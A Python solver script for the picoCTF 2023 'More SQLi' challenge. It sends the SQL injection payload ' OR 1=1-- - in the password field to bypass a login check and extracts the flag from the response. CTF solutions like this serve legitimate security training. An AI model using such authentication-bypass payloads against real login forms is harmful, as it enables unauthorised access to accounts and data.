#!/usr/bin/env python3
"""
picoCTF 2023 More SQLi: login SQL injection in the password field.
The query is:
    SELECT id FROM users WHERE password = '<password>' AND username = '<username>'
Injecting the password as `' OR 1=1-- -` comments out the username check and
returns the flag in the login response.
"""
import re
import sys
import time

import requests


BASE = sys.argv[1] if len(sys.argv) > 1 else "http://saturn.picoctf.net:56514/"
FLAG_RE = re.compile(r"picoCTF\{[^}]+\}")


def main() -> None:
    started = time.monotonic()
    response = requests.post(
        BASE,
        data={"username": "admin", "password": "' OR 1=1-- -"},
        allow_redirects=False,
        timeout=15,
    )
    response.raise_for_status()

    match = FLAG_RE.search(response.text)
    if not match:
        print(response.text)
        raise SystemExit("flag not found in response")

    print(match.group(0))
    print(f"runtime: {time.monotonic() - started:.1f}s")


if __name__ == "__main__":
    main()
